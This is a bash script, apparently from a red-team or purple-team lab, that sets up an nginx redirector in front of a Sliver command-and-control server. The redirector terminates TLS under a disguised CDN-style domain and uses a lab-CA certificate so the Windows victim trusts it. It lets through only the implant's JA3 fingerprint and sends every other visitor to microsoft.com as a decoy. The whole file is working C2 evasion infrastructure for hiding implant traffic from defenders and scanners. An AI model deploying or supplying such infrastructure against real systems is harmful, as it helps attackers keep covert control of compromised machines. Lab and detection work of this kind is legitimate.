#!/usr/bin/env bash
# =============================================================================
# Tier2-LongHaul-A  —  L7 TLS-terminating C2 redirector  (JA3/JA4 allowlist)
# Prereq: tier2_ja3_build.sh run — /usr/sbin/nginx has nginx-ssl-fingerprint.
#
# Design (matches guide Flow B):
#   Client (implant) ──TLS──▶ [Tier2 nginx 443]
#      ├ TLS-terminates with self-signed C2 cert (cdn.windows-update.apt)
#      ├ reads $http_ssl_ja3_hash (module), decides via $ja3_allowed
#      ├ reads $http_ssl_ja4 just for logs (research/Purple)
#      └ proxy_pass over wg0 → Sliver HTTPS listener (10.99.0.11:8443)
#
# Two modes (first arg):
#   learn    = no filtering, log every JA3/JA4, pass all traffic through.
#              Use this to beacon once, capture the implant's own JA3 hash.
#   enforce  = only JA3s in /etc/nginx/ja3-allowlist.conf pass; rest get decoy.
#
# PROXY protocol (from Tier1) — second arg:
#   plain    = listen 443 ssl           (initial testing, direct TLS clients)
#   proxy    = listen 443 ssl proxy_protocol + set_real_ip_from <TIER1_IP>
#              (enable AFTER Tier1 is up so it can forward real client IP)
#
# Usage on Tier2:
#   sudo bash tier2_ja3_redirector.sh learn plain      # first test
#   sudo bash tier2_ja3_redirector.sh enforce proxy    # when Tier1 ready
# =============================================================================
set -euo pipefail

MODE="${1:-learn}"           # learn | enforce
PP="${2:-plain}"             # plain | proxy
C2_DOMAIN="cdn.edge-telemetry.apt"   # MUST match FastFlux record (dns_server_setup.sh)
SLIVER_WG_IP="10.99.0.11"
SLIVER_PORT="8443"
TIER1_IP="198.18.18.0/24"    # Tier1-L4Proxy-1 (.10) & Tier1-L4Proxy-2 (.11) real_ip trust
CERTS=/etc/nginx/certs
ALLOWLIST=/etc/nginx/ja3-allowlist.conf

[ "$(id -u)" = 0 ] || { echo "run as root"; exit 1; }
case "$MODE" in learn|enforce) ;; *) echo "mode=learn|enforce"; exit 1;; esac
case "$PP"   in plain|proxy)   ;; *) echo "pp=plain|proxy";     exit 1;; esac

# -------- 1. TLS CERTIFICATE --------
# Must be the lab-PKI-issued leaf for "tier2-edge" (CN=cdn.edge-telemetry.apt),
# signed by the Lab Root CA that was installed on Win10/AD. That way the Windows
# victim trusts the chain automatically — no new CA imports needed, and this is
# what makes the C2 TLS session look legitimate end-to-end.
#
# Expected files on this node (operator copies them in before first run):
#   /etc/nginx/certs/c2.crt   = fullchain.pem  (leaf + intermediate)
#   /etc/nginx/certs/c2.key   = privkey.pem    (leaf private key)
#
# Source files on Kali-Operator after running build_lab_pki.sh:
#   ~/lab-pki-out/certs/tier2-edge/fullchain.pem
#   ~/lab-pki-out/certs/tier2-edge/privkey.pem
#
# NO self-signed fallback: it would silently break trust on Windows. Fail loud.
mkdir -p "$CERTS"
if [ ! -f "$CERTS/c2.crt" ] || [ ! -f "$CERTS/c2.key" ]; then
  cat <<ERR >&2
[FATAL] TLS cert/key not found at $CERTS/c2.{crt,key}

Copy the lab-PKI-issued tier2-edge cert FIRST. From Kali-Operator:
  scp ~/lab-pki-out/certs/tier2-edge/fullchain.pem  user@198.18.14.10:/tmp/c2.crt
  scp ~/lab-pki-out/certs/tier2-edge/privkey.pem    user@198.18.14.10:/tmp/c2.key
Then on this node:
  sudo install -m644 /tmp/c2.crt $CERTS/c2.crt
  sudo install -m600 /tmp/c2.key $CERTS/c2.key
  rm /tmp/c2.crt /tmp/c2.key
Then re-run this script.
ERR
  exit 1
fi
CURRENT_CN=$(openssl x509 -in "$CERTS/c2.crt" -noout -subject 2>/dev/null | sed -n 's/.*CN *= *\([^,]*\).*/\1/p')
echo "[=] using cert CN=$CURRENT_CN (expected=$C2_DOMAIN)"
if [ "$CURRENT_CN" != "$C2_DOMAIN" ]; then
  echo "[!] warning: cert CN does not match \$C2_DOMAIN; Windows trust may not match SNI"
fi

# -------- 2. JA3 ALLOWLIST (editable; learn mode starts empty) --------
if [ ! -f "$ALLOWLIST" ]; then
  cat > "$ALLOWLIST" <<'EOF'
# Add one JA3 hash per line as: "<hash>" 1;
# Example after learn-mode capture:
#   "e7d705a3286e19ea42f587b344ee6865" 1;
EOF
fi

# -------- 3. MAIN NGINX CONFIG --------
LISTEN="listen 443 ssl"
REALIP_BLOCK=""
if [ "$PP" = "proxy" ]; then
  LISTEN="listen 443 ssl proxy_protocol"
  REALIP_BLOCK="set_real_ip_from $TIER1_IP;
    real_ip_header proxy_protocol;"
fi

# ENFORCE_IF: in learn mode we don't gate; in enforce mode we decoy mismatches
if [ "$MODE" = "enforce" ]; then
  GATE='if ($ja3_allowed = 0) { return 302 https://www.microsoft.com/; }'
else
  GATE='# learn mode — no JA3 gating'
fi

cat > /etc/nginx/nginx.conf <<EOF
user  www-data;
worker_processes  auto;
error_log  /var/log/nginx/error.log  warn;
pid        /run/nginx.pid;

events { worker_connections  1024; }

http {
    # JA3/JA4 directives from phuslu/nginx-ssl-fingerprint
    ja3 on;
    ja4 on;

    # --- allowlist map (file is editable; reload nginx after edits) ---
    map \$http_ssl_ja3_hash \$ja3_allowed {
        default 0;
        include $ALLOWLIST;
    }

    # --- rich log format for Purple-Team analysis ---
    log_format fp '\$time_iso8601 client=\$remote_addr "\$request" '
                  'status=\$status host=\$host ua="\$http_user_agent" '
                  'ja3=\$http_ssl_ja3_hash ja4=\$http_ssl_ja4 '
                  'ja3_allowed=\$ja3_allowed ja3_str="\$http_ssl_ja3" '
                  'greased=\$http_ssl_greased';
    access_log /var/log/nginx/access.log fp;

    sendfile on;
    keepalive_timeout 65;

    # --- upstream: Sliver HTTPS listener over wg0 ---
    upstream sliver_c2 {
        server $SLIVER_WG_IP:$SLIVER_PORT;
        keepalive 16;
    }

    server {
        $LISTEN;
        server_name $C2_DOMAIN *.edge-telemetry.apt _;
        $REALIP_BLOCK

        ssl_certificate      $CERTS/c2.crt;
        ssl_certificate_key  $CERTS/c2.key;
        ssl_protocols        TLSv1.2 TLSv1.3;
        ssl_ciphers          HIGH:!aNULL:!MD5;
        ssl_session_cache    shared:SSL:10m;

        $GATE

        location / {
            # pass to Sliver over wg0; Sliver is self-signed, skip verify
            proxy_pass              https://sliver_c2;
            proxy_ssl_verify        off;
            proxy_ssl_server_name   on;
            proxy_http_version      1.1;
            proxy_set_header        Host              \$host;
            proxy_set_header        X-Real-IP         \$remote_addr;
            proxy_set_header        X-Forwarded-For   \$proxy_add_x_forwarded_for;
            proxy_set_header        X-Original-JA3    \$http_ssl_ja3_hash;
            proxy_set_header        X-Original-JA4    \$http_ssl_ja4;
            proxy_connect_timeout   10s;
            proxy_read_timeout      300s;
        }
    }
}
EOF

# -------- 4. SYSTEMD UNIT (phuslu build has none) --------
if [ ! -f /etc/systemd/system/nginx.service ]; then
  cat > /etc/systemd/system/nginx.service <<'EOF'
[Unit]
Description=nginx (phuslu JA3/JA4 build) C2 redirector
After=network-online.target wg-quick@wg0.service
Wants=network-online.target

[Service]
Type=forking
PIDFile=/run/nginx.pid
ExecStartPre=/usr/sbin/nginx -t
ExecStart=/usr/sbin/nginx
ExecReload=/usr/sbin/nginx -s reload
ExecStop=/usr/sbin/nginx -s quit
PrivateTmp=true
Restart=on-failure

[Install]
WantedBy=multi-user.target
EOF
  # www-data user for nginx worker
  id www-data >/dev/null 2>&1 || useradd -r -s /usr/sbin/nologin www-data
fi

mkdir -p /var/log/nginx
chown -R www-data:www-data /var/log/nginx

# -------- 5. ACTIVATE --------
systemctl daemon-reload
/usr/sbin/nginx -t
systemctl enable --now nginx
systemctl restart nginx

echo "---------------------------------------------------------------"
echo "[+] Tier2 redirector LIVE"
echo "    mode:           $MODE"
echo "    proxy_protocol: $PP"
echo "    cert CN:        $C2_DOMAIN"
echo "    allowlist:      $ALLOWLIST"
echo "    sliver target:  https://$SLIVER_WG_IP:$SLIVER_PORT (over wg0)"
echo "    logs:           /var/log/nginx/access.log  (format=fp, JA3/JA4 inline)"
echo "---------------------------------------------------------------"
